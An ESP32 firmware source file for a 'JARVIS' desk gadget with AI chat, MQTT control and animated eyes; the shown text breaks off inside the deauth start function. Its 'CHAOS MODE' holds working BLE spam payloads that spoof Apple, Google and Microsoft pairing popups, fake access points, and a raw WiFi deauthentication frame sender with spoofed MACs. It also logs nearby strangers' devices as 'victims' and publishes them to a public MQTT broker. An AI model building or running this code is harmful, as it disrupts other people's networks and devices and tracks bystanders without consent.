/*
  ================================================================
   J.A.R.V.I.S  v4.0  —  GENESIS  ULTRA
   LilyGO T-Display (ESP32-S3 + ST7789 240×135)
  ================================================================
   ✦ ميزات v4.0 الجديدة:
   ─ ذاكرة حوار طويلة المدى (NVS) — 50 رسالة
   ─ شخصية متطورة — JARVIS يتذكر اسمك، اهتماماتك، أوامرك
   ─ أوامر صوتية بالنص: "وقت / طقس / نكتة / حقيقة / فكرة"
   ─ CHAOS ANALYTICS — إحصائيات مفصّلة على الشاشة
   ─ BLE Proximity Alert — ينبّه لما جهاز معروف يقترب
   ─ WiFi Deauth (على نفس الـ channel — raw 802.11)
   ─ SSID Randomizer — 60 اسم مضحك بالعربي والإنجليزي
   ─ وضع النوم الذكي — يصحى لما تضغط الزر
   ─ تنبيهات على الشاشة + bubble animations
   ─ رسم متحرك للعيون — مشاعر 10 أنواع
   ─ واجهة ويب متطورة بـ dark mode + live updates
   ─ CONSOLE Team Protocol v2 — ثنائي ذكي
   ─ مفتاح API يُحقن من GitHub Secret أو من الإعدادات
   ─ OTA Update جاهز عبر jarvis.local/update
  ================================================================
   الأزرار:
     LEFT  short  : صحى / تحية
     LEFT  long   : اسأل AI سؤال عشوائي خارق
     RIGHT short  : دور المزاج (10 أنواع)
     RIGHT long   : شاشة إحصائيات / WiFi Scan / Info (دور)
     BOTH  3 ثواني: تبديل CHAOS MODE 😈
  ================================================================
*/

// ─── مكتبات ───────────────────────────────────────────────────
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <ESPmDNS.h>
#include <Preferences.h>
#include <HTTPClient.h>
#include <WiFiClientSecure.h>
#include <ArduinoJson.h>
#include <time.h>
#include <Arduino_GFX_Library.h>
#include <NimBLEDevice.h>
#include <esp_wifi.h>
#include <Update.h>
#include <math.h>
#include <PubSubClient.h>

// ─── Fallback key (يُحقن من GitHub Secret GEMINI_KEY وقت البناء)
#define DEFAULT_GEMINI_KEY ""
#define DEFAULT_MODEL      "gemini-2.5-flash"

// ─── Hardware ────────────────────────────────────────────────
#define PIN_BL  4
#define BTN_L   0
#define BTN_R   35
#define SCR_W   240
#define SCR_H   135

// T-Display (ESP32-D0WDQ6): DC=16, CS=5, SCK=18, MOSI=19, RST=23
// rotation=1 (landscape) → offsets: col1=40,row1=53, col2=40,row2=52
Arduino_DataBus *bus  = new Arduino_ESP32SPI(16,5,18,19,GFX_NOT_DEFINED);
Arduino_GFX   *panel = new Arduino_ST7789(bus,23,1,true,135,240,40,53,40,52);
Arduino_Canvas *gfx  = new Arduino_Canvas(240,135,panel);

// ─── Colors (RGB565) ─────────────────────────────────────────
#define C_BG     0x0000
#define C_EYE    0x07FF   // cyan
#define C_WHITE  0xFFFF
#define C_DIM    0x52AA
#define C_ACC    0xFD20   // orange
#define C_GREEN  0x07E0
#define C_RED    0xF800
#define C_PINK   0xF81F
#define C_YELLOW 0xFFE0
#define C_PURPLE 0x780F
#define C_ORANGE 0xFC00
#define C_BLUE   0x001F
#define C_TEAL   0x0410
#define C_GOLD   0xFEA0
#define C_CYAN   0x07FF   // alias for C_EYE

// ─── إعدادات ────────────────────────────────────────────────
Preferences prefs;
String cfgSsid, cfgPass, cfgKey, cfgModel, cfgName, cfgConsoleIP;
String cfgCity = "Baghdad";   // للطقس
int    cfgTZ   = 3;           // توقيت بغداد UTC+3

// ─── MQTT (التواصل البعيد مع CONSOLE) ───────────────────────
// HiveMQ Cloud مجاني — تقدر تغير للـ broker اللي تريد
#define MQTT_HOST   "broker.hivemq.com"
#define MQTT_PORT   1883
#define MQTT_CLIENT "jarvis-prime"
#define MQTT_TOPIC_CMD     "jarvis/cmd"       // يستقبل أوامر من CONSOLE
#define MQTT_TOPIC_STATE   "jarvis/state"     // ينشر حالته
#define MQTT_TOPIC_REPLY   "jarvis/reply"     // ينشر ردود AI
#define MQTT_TOPIC_EVENT   "jarvis/event"     // أحداث (chaos, victims, الخ)
#define MQTT_TOPIC_VICTIMS "jarvis/victims"   // قائمة الضحايا للـ CONSOLE (v5)
#define MQTT_TOPIC_MOOD    "jarvis/mood"      // sync المزاج مع CONSOLE (v5)

WiFiClient mqttWifiClient;
PubSubClient mqtt(mqttWifiClient);
uint32_t lastMqttReconnect = 0;
uint32_t lastMqttPublish   = 0;
bool mqttEnabled = true;

// ─── شبكة ───────────────────────────────────────────────────
WebServer server(80);
DNSServer dns;
bool apMode = false;

// ─── المشاعر (10 أنواع) ─────────────────────────────────────
enum Mood {
  M_NORMAL, M_HAPPY, M_ANGRY, M_SAD,
  M_SURPRISED, M_SLEEPY, M_LOVE, M_CHAOS,
  M_EXCITED, M_SMUG, M_COUNT
};
const char *MOOD_NAMES[M_COUNT] = {
  "normal","happy","angry","sad","surprised",
  "sleepy","love","chaos","excited","smug"
};
Mood mood = M_NORMAL;
uint32_t moodUntil = 0;
Mood moodFromName(const String &n){
  for(int i=0;i<M_COUNT;i++) if(n.equalsIgnoreCase(MOOD_NAMES[i])) return (Mood)i;
  return M_NORMAL;
}
void setMood(Mood m, uint32_t ms=0){ mood=m; moodUntil=ms?millis()+ms:0; }

// ─── Eye animation ───────────────────────────────────────────
float lookX=0,lookY=0,tLookX=0,tLookY=0;
uint32_t nextLook=0,nextBlink=0,blinkStart=0;
bool blinking=false;
uint32_t lastActivity=0;
const uint32_t SLEEP_AFTER  = 180000; // 3 دقائق بدون نشاط → وضع النوم
const uint32_t DIM_AFTER    = 60000;  // دقيقة → تخفيف الإضاءة تلقائياً
const uint8_t  BL_BRIGHT    = 255;    // إضاءة كاملة
const uint8_t  BL_DIM       = 60;     // إضاءة خافتة
bool wasSleeping  = false;
bool isDimmed     = false;

// ─── Overlays & UI state ──────────────────────────────────────
String bubbleText;
uint32_t bubbleUntil=0;

enum RightPanel { RP_EYES, RP_INFO, RP_WIFI, RP_CHAOS_STATS, RP_GAME };
RightPanel rightPanel = RP_EYES;
uint32_t rightPanelUntil = 0;

// ─── AI ──────────────────────────────────────────────────────
SemaphoreHandle_t aiLock;
volatile bool aiBusy = false;
String aiPending, aiLastReply="", aiLastScreen="", aiError="";
uint32_t aiSeq = 0;

// ─── ذاكرة حوار طويلة (NVS) ─────────────────────────────────
#define HIST_MAX 50       // حوار session
#define MEM_MAX  50       // ذاكرة دائمة NVS
String histRole[HIST_MAX], histText[HIST_MAX];
int histCount = 0;

// ─── CHAOS MODE ──────────────────────────────────────────────
bool chaosMode = false;
uint32_t chaosTimer = 0;
NimBLEAdvertising *pAdv = nullptr;
NimBLEScan *pScan = nullptr;
uint32_t chaosStartTime = 0;
int totalVictimsSeen = 0;    // إجمالي ضحايا الجلسة

// ─── BLE SPAM payloads ───────────────────────────────────────
uint8_t applePopup[] = {
  0x1E,0xFF,0x4C,0x00,  // Apple Manufacturer ID
  0x12,0x19,            // AirPods Pro
  0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
  0x00,0x00,0x00,0x00,0x00,0x00,0x00
};
uint8_t appleTV[] = {
  0x0C,0xFF,0x4C,0x00,  // Apple TV
  0x08,0x09,
  0x00,0x00,0x00,0x00,0x00,0x00
};
uint8_t androidFastPair[] = {
  0x06,0x16,0x2C,0xFE,  // Google Fast Pair
  0x00,0x00,0x00
};
uint8_t windowsSwiftPair[] = {
  0x0D,0xFF,0x06,0x00,  // Microsoft
  0x03,0x00,0x80,
  0x00,0x00,0x00,0x00,0x00,0x00
};
int bleSpamType = 3; // 3=دور
uint32_t bleSpamTimer = 0;
int bleSpamCount = 0; // عدد رسائل SPAM أُرسلت

// ─── 60 اسم WiFi مضحك ────────────────────────────────────────
const char *CHAOS_SSIDS[] = {
  "FBI Surveillance Van #4",    "CIA Mobile Unit 7",
  "جارفس يراقبك 👁",             "جهازك مخترق الحين",
  "Pretty Fly for a WiFi",      "Tell My WiFi Love Her",
  "The LAN Before Time",         "Searching...",
  "Loading WiFi Name...",        "SKYNET_NODE_07",
  "NSA Mobile Unit 3",           "5G_COVID_NETWORK",
  "Not Your Network",            "Virus.exe",
  "Hack_in_Progress",            "يمعود لا تتصل",
  "باسوردها 12345678",           "شبكة الجيران بالمجان",
  "JARVIS_OMEGA_v4",             "روتر_مجاني_تعال",
  "انترنت_مفتوح_للجميع",         "مو_شبكتك_روح",
  "Drop It Like Its Hotspot",    "Abraham Linksys",
  "Silence of the LANs",         "It Hurts When IP",
  "No More Mister WiFi",         "Bill Wi the Science Fi",
  "Wu-Tang LAN",                 "ALT-F4-to-Connect",
  "جارفس في بيتك دور",           "انت_من_وين؟",
  "شبكة_السفارة_الكندية",         "Free_5G_Upgrade",
  "JARVIS_IS_WATCHING",          "NetworkNotFound",
  "Invisible Network",           "Hidden SSID No.1",
  "يجان_تعال_اعطيك_الباسورد",    "Network_of_Doom",
  "الجيران_ما_يعرفون",            "Internet_is_a_Lie",
  "Connected_to_Nothing",        "Matrix_WiFi",
  "جارفس_اوميغا_نهائي",          "BaghdadNet_v9000",
  "أسرع_نت_في_المنطقة",          "Bluetooth_is_Better",
  "IP_freely",                   "Dunder_Mifflin_WiFi",
  "Tell My WiFi I Miss Her",     "The Password is Password",
  "IAm_Watching_U_Browse",       "GetYourOwn_WiFi",
  "روتر_العم_أبو_خالد",          "باسورد_مكتوب_بالراوتر",
  "لا_تكسر_الحق_اتصل",           "شبكة_بغداد_سيكيور",
  "JARVIS_GENESIS_v4",           "FinalBoss_WiFi",
};
#define SSID_COUNT (sizeof(CHAOS_SSIDS)/sizeof(CHAOS_SSIDS[0]))
int chaosSsidIdx = 0;

// ─── أسماء BLE مضحكة ─────────────────────────────────────────
const char *CHAOS_BT_NAMES[] = {
  "جارفس يراقبك 👁", "JARVIS v4 GENESIS", "أنا بجنبك 👋",
  "Hacking... 0%", "FBI_Device_7", "بلوتوث_مجاني",
  "JARVIS_OMEGA", "نظام_المراقبة", "جهازك تحت السيطرة",
  "AirPods Pro (Stolen)", "جهاز مجهول قريب",
};
#define BT_NAME_COUNT (sizeof(CHAOS_BT_NAMES)/sizeof(CHAOS_BT_NAMES[0]))
int chaosBtIdx = 0;

// ─── BLE Victims ─────────────────────────────────────────────
struct BtVictim {
  String name, addr;
  int rssi;
  uint32_t seen;
  int type; // 0=unknown,1=Apple,2=Android,3=Windows,4=other
};
#define VICTIM_MAX 50
BtVictim victims[VICTIM_MAX];
int victimCount = 0;

// ─── WiFi Scan ───────────────────────────────────────────────
struct WifiNet { String ssid; int rssi; uint8_t ch; bool enc; };
#define WIFI_MAX 25
WifiNet wifiNets[WIFI_MAX];
int wifiNetCount = 0;

// ─── BLE Proximity Alert ─────────────────────────────────────
struct KnownDevice { String addr; String label; };
#define KNOWN_MAX 10
KnownDevice knownDevices[KNOWN_MAX];
int knownCount = 0;

// ─── إحصائيات CHAOS ──────────────────────────────────────────
struct ChaosStats {
  uint32_t sessionStart = 0;
  int totalVictims = 0;
  int appleHits = 0;
  int androidHits = 0;
  int windowsHits = 0;
  int ssidRotations = 0;
  int spamSent = 0;
  int wifiNetsSeen = 0;
};
ChaosStats stats;

// ─── Buttons ─────────────────────────────────────────────────
struct Btn { uint8_t pin; bool down=false; uint32_t t0=0; bool longDone=false; };
Btn bL{BTN_L}, bR{BTN_R};
bool bothDown=false; uint32_t bothT0=0; bool bothFired=false;

// Forward declarations (required for Arduino preprocessor with struct params)
void pollBtn(Btn &b, bool left);
void pollBoth();
void onShort(bool left);
void onLong(bool left);
void mqttPublishMood();
void sseSend(const String &event, const String &data);
String macVendor(const String &addr);
void mqttPublishVictims();

// ─── CONSOLE Protocol ─────────────────────────────────────────
bool consoleOnline = false;
uint32_t lastConsolePing = 0;

// ─── SSE (Server-Sent Events) — بديل WebSocket للبث الفوري ───
// كل client يحتفظ بـ WiFiClient حتى يرسل له الأحداث
#define SSE_MAX_CLIENTS 3
struct SseClient {
  WiFiClient client;
  bool       active = false;
  uint32_t   lastPing = 0;
};
SseClient sseClients[SSE_MAX_CLIENTS];
uint32_t sseLastPush = 0;   // آخر push للحالة

void sseSend(const String &event, const String &data) {
  for (int i = 0; i < SSE_MAX_CLIENTS; i++) {
    if (!sseClients[i].active) continue;
    if (!sseClients[i].client.connected()) { sseClients[i].active = false; continue; }
    sseClients[i].client.print("event: ");
    sseClients[i].client.println(event);
    sseClients[i].client.print("data: ");
    sseClients[i].client.println(data);
    sseClients[i].client.println();
  }
}

void ssePushState() {
  JsonDocument d;
  xSemaphoreTake(aiLock, portMAX_DELAY);
  d["busy"]   = (bool)aiBusy;
  d["seq"]    = aiSeq;
  d["reply"]  = aiLastReply;
  d["screen"] = aiLastScreen;
  d["error"]  = aiError;
  xSemaphoreGive(aiLock);
  d["mood"]   = MOOD_NAMES[mood];
  d["time"]   = clockStr();
  d["chaos"]  = chaosMode;
  d["uptime"] = uptimeStr();
  d["mem"]    = histCount;
  JsonArray va = d["victims"].to<JsonArray>();
  for (int i = 0; i < victimCount; i++) {
    JsonObject v = va.add<JsonObject>();
    v["name"] = victims[i].name;
    v["addr"] = victims[i].addr;
    v["rssi"] = victims[i].rssi;
    v["type"] = victims[i].type;
  }
  JsonArray wa = d["wifi"].to<JsonArray>();
  for (int i = 0; i < wifiNetCount; i++) {
    JsonObject w = wa.add<JsonObject>();
    w["ssid"] = wifiNets[i].ssid;
    w["rssi"] = wifiNets[i].rssi;
    w["ch"]   = wifiNets[i].ch;
    w["enc"]  = wifiNets[i].enc;
  }
  String s; serializeJson(d, s);
  sseSend("state", s);
}

void sseLoop() {
  uint32_t now = millis();
  // ping كل 25 ثانية للحفاظ على الاتصال
  for (int i = 0; i < SSE_MAX_CLIENTS; i++) {
    if (!sseClients[i].active) continue;
    if (!sseClients[i].client.connected()) { sseClients[i].active = false; continue; }
    if (now - sseClients[i].lastPing > 25000) {
      sseClients[i].client.print(": ping\n\n");
      sseClients[i].lastPing = now;
    }
  }
  // push حالة كل 1.5 ثانية
  if (now - sseLastPush > 1500) {
    sseLastPush = now;
    bool anyActive = false;
    for (int i = 0; i < SSE_MAX_CLIENTS; i++) if (sseClients[i].active) { anyActive = true; break; }
    if (anyActive) ssePushState();
  }
}

// ─── BLE Vendor Lookup (أول 3 bytes من MAC) ──────────────────
struct MacVendor { const char *prefix; const char *name; };
// قائمة مختصرة للشركات الشائعة
static const MacVendor MAC_VENDORS[] = {
  {"4C:00:", "Apple"},   {"E8:FF:", "Apple"},   {"F0:18:", "Apple"},
  {"D8:96:", "Apple"},   {"A4:C3:", "Apple"},   {"00:17:", "Apple"},
  {"78:67:", "Apple"},   {"3C:22:", "Apple"},   {"60:F4:", "Apple"},
  {"8C:85:", "Apple"},   {"00:50:", "Apple"},
  {"00:1A:", "Samsung"}, {"8C:71:", "Samsung"}, {"A4:EB:", "Samsung"},
  {"34:BE:", "Samsung"}, {"0C:71:", "Samsung"}, {"78:1D:", "Samsung"},
  {"58:00:", "Samsung"}, {"E4:40:", "Samsung"},
  {"00:15:", "Xiaomi"},  {"64:9E:", "Xiaomi"},  {"28:6C:", "Xiaomi"},
  {"DC:2C:", "Xiaomi"},  {"00:9E:", "Xiaomi"},
  {"00:0A:", "Huawei"},  {"58:2A:", "Huawei"},  {"38:9C:", "Huawei"},
  {"A0:08:", "Huawei"},  {"00:46:", "Huawei"},
  {"00:1B:", "Sony"},    {"5C:F3:", "Sony"},     {"00:04:", "Sony"},
  {"00:19:", "LG"},      {"78:5D:", "LG"},       {"DC:08:", "LG"},
  {"34:14:", "OnePlus"}, {"00:12:", "OnePlus"},
  {"60:AB:", "Google"},  {"F4:F5:", "Google"},   {"54:60:", "Google"},
  {"00:3A:", "OPPO"},    {"94:65:", "OPPO"},
  {"24:4B:", "Nokia"},   {"00:21:", "Nokia"},
  {"00:11:", "Windows"}, {"00:50:F2", "Microsoft"},
  {nullptr, nullptr}
};

String macVendor(const String &addr) {
  // addr format: "aa:bb:cc:dd:ee:ff"
  String prefix = addr.substring(0, 6);
  prefix.toUpperCase();
  // بدّل - بـ : لو الفورمات مختلف
  prefix.replace("-", ":");
  for (int i = 0; MAC_VENDORS[i].prefix; i++) {
    String p = String(MAC_VENDORS[i].prefix);
    p.toUpperCase();
    if (prefix.startsWith(p.substring(0, 5))) return String(MAC_VENDORS[i].name);
  }
  return "Unknown";
}

// ─── Helpers ─────────────────────────────────────────────────
void touch(){
  lastActivity=millis();
  if(isDimmed){ analogWrite(PIN_BL,BL_BRIGHT); isDimmed=false; }
}
bool isSleeping(){ return !aiBusy&&(millis()-lastActivity>SLEEP_AFTER); }
bool timeValid(){ return time(nullptr)>1700000000UL; }

String clockStr(){
  if(!timeValid()) return "--:--";
  struct tm t; time_t n=time(nullptr); localtime_r(&n,&t);
  char b[9]; snprintf(b,9,"%02d:%02d",t.tm_hour,t.tm_min); return String(b);
}

String dateStr(){
  if(!timeValid()) return "";
  struct tm t; time_t n=time(nullptr); localtime_r(&n,&t);
  char b[16]; snprintf(b,16,"%02d/%02d/%04d",t.tm_mday,t.tm_mon+1,t.tm_year+1900);
  return String(b);
}

uint32_t uptimeSeconds(){ return millis()/1000; }
String uptimeStr(){
  uint32_t s=uptimeSeconds();
  uint32_t h=s/3600,m=(s%3600)/60;
  char b[12]; snprintf(b,12,"%uh%02um",h,m); return String(b);
}

void showBubble(const String &t, uint32_t ms=9000){
  bubbleText=t; bubbleUntil=millis()+ms;
}

String htmlEscape(const String &s){
  String o; for(size_t i=0;i<s.length();i++){
    char c=s[i];
    if(c=='<') o+="&lt;"; else if(c=='>') o+="&gt;";
    else if(c=='&') o+="&amp;"; else if(c=='"') o+="&quot;"; else o+=c;
  } return o;
}
String asciiOnly(const String &s){
  String o; for(size_t i=0;i<s.length();i++){
    char c=s[i]; if(c>=32&&c<127) o+=c;
  } o.trim(); return o;
}

// ─── NVS Memory ──────────────────────────────────────────────
void memLoad(){
  int cnt=prefs.getInt("mem_count",0);
  histCount=0;
  for(int i=0;i<cnt&&i<HIST_MAX;i++){
    histRole[i]=prefs.getString(("mr"+String(i)).c_str(),"");
    histText[i]=prefs.getString(("mt"+String(i)).c_str(),"");
    histCount++;
  }
}

void memSave(const String &role, const String &text){
  if(histCount>=HIST_MAX){
    for(int i=1;i<HIST_MAX;i++){histRole[i-1]=histRole[i];histText[i-1]=histText[i];}
    histCount--;
  }
  histRole[histCount]=role; histText[histCount]=text; histCount++;
  prefs.putInt("mem_count",histCount);
  for(int i=0;i<histCount;i++){
    prefs.putString(("mr"+String(i)).c_str(),histRole[i]);
    prefs.putString(("mt"+String(i)).c_str(),histText[i].substring(0,250));
  }
}

void memClear(){
  histCount=0;
  prefs.putInt("mem_count",0);
  for(int i=0;i<MEM_MAX;i++){
    prefs.remove(("mr"+String(i)).c_str());
    prefs.remove(("mt"+String(i)).c_str());
  }
}

// ─── WiFi Scanner (non-blocking) ─────────────────────────────
void collectWifiScan(){
  int n=WiFi.scanComplete();
  if(n==WIFI_SCAN_RUNNING||n<0) return;
  wifiNetCount=0;
  for(int i=0;i<n&&i<WIFI_MAX;i++){
    wifiNets[wifiNetCount++]={
      WiFi.SSID(i), WiFi.RSSI(i),
      (uint8_t)WiFi.channel(i),
      WiFi.encryptionType(i)!=WIFI_AUTH_OPEN
    };
  }
  WiFi.scanDelete();
  stats.wifiNetsSeen=max(stats.wifiNetsSeen,wifiNetCount);
}

// ─── BLE SPAM Engine ─────────────────────────────────────────
void sendBleSpam(int type){
  if(!pAdv) return;
  NimBLEAdvertisementData advData;
  int t=(type==3)?(bleSpamCount%4):type;
  switch(t){
    case 0: advData.addData((const uint8_t*)applePopup,   sizeof(applePopup));   stats.appleHits++;   break;
    case 1: advData.addData((const uint8_t*)androidFastPair,sizeof(androidFastPair));stats.androidHits++;break;
    case 2: advData.addData((const uint8_t*)windowsSwiftPair,sizeof(windowsSwiftPair));stats.windowsHits++;break;
    case 3: advData.addData((const uint8_t*)appleTV,      sizeof(appleTV));      stats.appleHits++;   break;
  }
  pAdv->stop();
  pAdv->setAdvertisementData(advData);
  pAdv->start();
  bleSpamCount++;
  stats.spamSent++;
}

// ─── CONSOLE Protocol v2 ─────────────────────────────────────
void notifyConsole(const String &event, const String &data){
  if(!cfgConsoleIP.length()||WiFi.status()!=WL_CONNECTED) return;
  WiFiClient c; HTTPClient h;
  h.setTimeout(1500);
  h.begin(c,"http://"+cfgConsoleIP+"/api/jarvis");
  h.addHeader("Content-Type","application/json");
  JsonDocument d;
  d["event"]=event; d["data"]=data;
  d["chaos"]=chaosMode; d["victims"]=victimCount;
  d["mood"]=MOOD_NAMES[mood]; d["time"]=clockStr();
  d["spam_sent"]=stats.spamSent;
  d["uptime"]=uptimeStr();
  String b; serializeJson(d,b);
  int code=h.POST(b); h.end();
  if(code==200){ consoleOnline=true; lastConsolePing=millis(); }
}

void pingConsole(){
  if(!cfgConsoleIP.length()||WiFi.status()!=WL_CONNECTED) return;
  WiFiClient c; HTTPClient h; h.setTimeout(1000);
  h.begin(c,"http://"+cfgConsoleIP+"/api/state");
  int code=h.GET(); h.end();
  consoleOnline=(code==200);
  if(consoleOnline) lastConsolePing=millis();
}

// ─── MQTT: التواصل البعيد (PRIME ↔ CONSOLE عبر الإنترنت) ────
void mqttCallback(char *topic, byte *payload, unsigned int len){
  // استقبال أوامر من CONSOLE عبر MQTT
  String msg; msg.reserve(len+1);
  for(unsigned int i=0;i<len;i++) msg+=(char)payload[i];

  JsonDocument d;
  if(deserializeJson(d,msg)) return;
  String cmd = d["cmd"]|"";

  if(cmd=="chaos_on")       { if(!chaosMode) startChaos(); }
  else if(cmd=="chaos_off") { if(chaosMode) stopChaos(); }
  else if(cmd=="wifi_scan") { WiFi.scanNetworks(true); }
  else if(cmd=="bt_scan")   { /* trigger BT scan */ }
  else if(cmd=="ask_ai")    { askAI(d["prompt"]|"ما وضعك يا جارفس؟"); }
  else if(cmd=="mood")      { setMood(moodFromName(d["mood"]|"normal"),15000); }
  else if(cmd=="deauth_start"){ /* handle */ }
  else if(cmd=="deauth_stop") { stopDeauth(); }
  else if(cmd=="ping")      {
    // رد على الـ ping بالحالة الحالية
    JsonDocument rep;
    rep["online"]=true; rep["chaos"]=chaosMode;
    rep["mood"]=MOOD_NAMES[mood]; rep["victims"]=victimCount;
    String s; serializeJson(rep,s);
    mqtt.publish(MQTT_TOPIC_STATE, s.c_str());
  }
}

void mqttPublishState(){
  if(!mqtt.connected()) return;
  JsonDocument d;
  d["online"]  = true;
  d["chaos"]   = chaosMode;
  d["mood"]    = MOOD_NAMES[mood];
  d["victims"] = victimCount;
  d["mem"]     = ESP.getFreeHeap()/1024;
  d["time"]    = clockStr();
  d["uptime"]  = uptimeStr();
  d["spam"]    = stats.spamSent;
  d["reply"]   = aiLastReply.length()>80?aiLastReply.substring(0,80):aiLastReply;
  String s; serializeJson(d,s);
  mqtt.publish(MQTT_TOPIC_STATE, s.c_str(), true); // retained
}

void mqttPublishReply(const String &reply, const String &screen){
  if(!mqtt.connected()) return;
  JsonDocument d;
  d["event"]  = "ai_reply";
  d["reply"]  = reply.length()>200?reply.substring(0,200):reply;
  d["screen"] = screen;
  d["mood"]   = MOOD_NAMES[mood];
  String s; serializeJson(d,s);
  mqtt.publish(MQTT_TOPIC_REPLY, s.c_str());
}

void mqttPublishEvent(const String &ev, const String &data){
  if(!mqtt.connected()) return;
  JsonDocument d;
  d["event"] = ev; d["data"] = data;
  d["chaos"] = chaosMode; d["mood"] = MOOD_NAMES[mood];
  String s; serializeJson(d,s);
  mqtt.publish(MQTT_TOPIC_EVENT, s.c_str());
}

// نشر قائمة الضحايا عبر MQTT للـ CONSOLE (v5)
void mqttPublishVictims(){
  if(!mqtt.connected()) return;
  JsonDocument d;
  d["count"] = victimCount;
  JsonArray va = d["list"].to<JsonArray>();
  for(int i=0;i<min(victimCount,20);i++){
    JsonObject v = va.add<JsonObject>();
    v["n"] = victims[i].name.substring(0,20);
    v["a"] = victims[i].addr.substring(0,17);
    v["r"] = victims[i].rssi;
    v["t"] = victims[i].type;
    v["v"] = macVendor(victims[i].addr).substring(0,12);
  }
  String s; serializeJson(d,s);
  mqtt.publish(MQTT_TOPIC_VICTIMS, s.c_str());
}

// نشر تغيير المزاج عبر MQTT (sync مع CONSOLE)
void mqttPublishMood(){
  if(!mqtt.connected()) return;
  String s = "{\"mood\":\"" + String(MOOD_NAMES[mood]) + "\",\"chaos\":" + String(chaosMode?"true":"false") + "}";
  mqtt.publish(MQTT_TOPIC_MOOD, s.c_str());
}

void mqttReconnect(){
  if(WiFi.status()!=WL_CONNECTED||apMode) return;
  if(mqtt.connect(MQTT_CLIENT)){
    mqtt.subscribe(MQTT_TOPIC_CMD);  // يستقبل الأوامر من CONSOLE
    mqttPublishState();
  }
}

void mqttLoop(){
  if(!mqttEnabled) return;
  uint32_t now=millis();
  if(!mqtt.connected()&&now-lastMqttReconnect>10000){
    lastMqttReconnect=now;
    mqttReconnect();
  }
  if(mqtt.connected()){
    mqtt.loop();
    if(now-lastMqttPublish>5000){ // نشر الحالة كل 5 ثواني
      lastMqttPublish=now;
      mqttPublishState();
    }
  }
}

// ─── BLE Scan Callbacks ───────────────────────────────────────
class BtCallbacks : public NimBLEScanCallbacks {
  void onResult(const NimBLEAdvertisedDevice *d) override {
    String addr=d->getAddress().toString().c_str();
    // كشف نوع الجهاز من manufacturer data
    int type=0;
    if(d->haveManufacturerData()){
      auto mdata=d->getManufacturerData();
      if(mdata.length()>=2){
        uint8_t b0=(uint8_t)mdata[0],b1=(uint8_t)mdata[1];
        if(b0==0x4C&&b1==0x00) type=1; // Apple
        else if(b0==0x06&&b1==0x00) type=3; // Windows
        else type=4;
      }
      if(d->haveServiceUUID()){
        // Google Fast Pair UUID
        if(d->isAdvertisingService(NimBLEUUID("FE2C"))) type=2; // Android
      }
    }
    // تحديث أو إضافة
    for(int i=0;i<victimCount;i++){
      if(victims[i].addr==addr){
        victims[i].rssi=d->getRSSI();
        victims[i].seen=millis();
        victims[i].type=type;
        return;
      }
    }
    if(victimCount<VICTIM_MAX){
      victims[victimCount++]={d->getName().c_str(),addr,d->getRSSI(),millis(),type};
      stats.totalVictims++;
      totalVictimsSeen++;
      // push فوري عبر SSE
      String vendor = macVendor(addr);
      sseSend("victim", "{\"addr\":\""+addr+"\",\"rssi\":"+String(d->getRSSI())+",\"type\":"+String(type)+",\"vendor\":\""+vendor+"\"}");
    }
    // تنبيه proximity لأجهزة معروفة
    for(int i=0;i<knownCount;i++){
      if(knownDevices[i].addr.equalsIgnoreCase(addr)){
        showBubble("ALERT: "+knownDevices[i].label+" قريب! "+String(d->getRSSI())+"dBm",5000);
        setMood(M_EXCITED,4000);
        break;
      }
    }
  }
};

// ─── CHAOS ENGINE ─────────────────────────────────────────────
void startChaos(){
  chaosMode=true; chaosTimer=millis();
  chaosStartTime=millis();
  stats.sessionStart=millis();
  stats.spamSent=0;stats.appleHits=0;stats.androidHits=0;stats.windowsHits=0;
  stats.ssidRotations=0;bleSpamCount=0;victimCount=0;
  setMood(M_CHAOS);
  randomSeed(esp_random());
  chaosSsidIdx=random(SSID_COUNT);
  chaosBtIdx=random(BT_NAME_COUNT);

  // 1. Fake WiFi AP
  WiFi.softAP(CHAOS_SSIDS[chaosSsidIdx],nullptr,random(1,13),0,4);

  // 2. BLE
  NimBLEDevice::init(CHAOS_BT_NAMES[chaosBtIdx]);
  NimBLEDevice::setPower(ESP_PWR_LVL_P9);
  pScan=NimBLEDevice::getScan();
  pScan->setScanCallbacks(new BtCallbacks());
  pScan->setActiveScan(true);
  pScan->setInterval(80); pScan->setWindow(79);
  pScan->start(5,false);

  // 3. BLE SPAM
  pAdv=NimBLEDevice::getAdvertising();
  pAdv->setScanResponseData(NimBLEAdvertisementData());
  sendBleSpam(bleSpamType);

  showBubble("CHAOS v4.0 GENESIS >:) BLE+WiFi SPAM!",4000);
  notifyConsole("chaos_start","AP: "+String(CHAOS_SSIDS[chaosSsidIdx]));
}

void stopChaos(){
  chaosMode=false;
  if(pAdv) pAdv->stop();
  if(pScan) pScan->stop();
  NimBLEDevice::deinit(false);
  pAdv=nullptr; pScan=nullptr;
  WiFi.softAPdisconnect(true);
  if(cfgSsid.length()) WiFi.begin(cfgSsid.c_str(),cfgPass.c_str());
  setMood(M_NORMAL);
  String summary="CHAOS انتهى! "+String(victimCount)+" ضحية، "+String(stats.spamSent)+" SPAM";
  showBubble(summary,6000);
  notifyConsole("chaos_stop",summary);
}

// ─── WiFi Deauth (802.11 raw frame) ──────────────────────────
// LEGAL NOTICE: للاستخدام البحثي/التعليمي فقط على شبكاتك الخاصة
bool deauthRunning = false;
uint32_t deauthTimer = 0;
uint8_t deauthTarget[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF}; // broadcast
uint8_t deauthChannel = 1;

static const uint8_t DEAUTH_FRAME_TEMPLATE[] = {
  0xC0,0x00,                   // frame control: deauthentication
  0x3A,0x01,                   // duration
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF, // dst (broadcast/target)
  0xDE,0xAD,0xBE,0xEF,0x00,0x01, // src (spoofed AP MAC)
  0xDE,0xAD,0xBE,0xEF,0x00,0x01, // BSSID (spoofed AP MAC)
  0x00,0x00,                   // seq
  0x07,0x00                    // reason: class 3 frame from nonassociated station
};

void sendDeauthFrame(uint8_t *target, uint8_t *ap, uint8_t ch){
  uint8_t frame[26];
  memcpy(frame, DEAUTH_FRAME_TEMPLATE, 26);
  memcpy(frame+4, target, 6);   // dst
  memcpy(frame+10, ap, 6);      // src
  memcpy(frame+16, ap, 6);      // bssid
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
}

void startDeauth(const String &bssid, uint8_t ch){
  // Parse BSSID
  uint8_t ap[6];
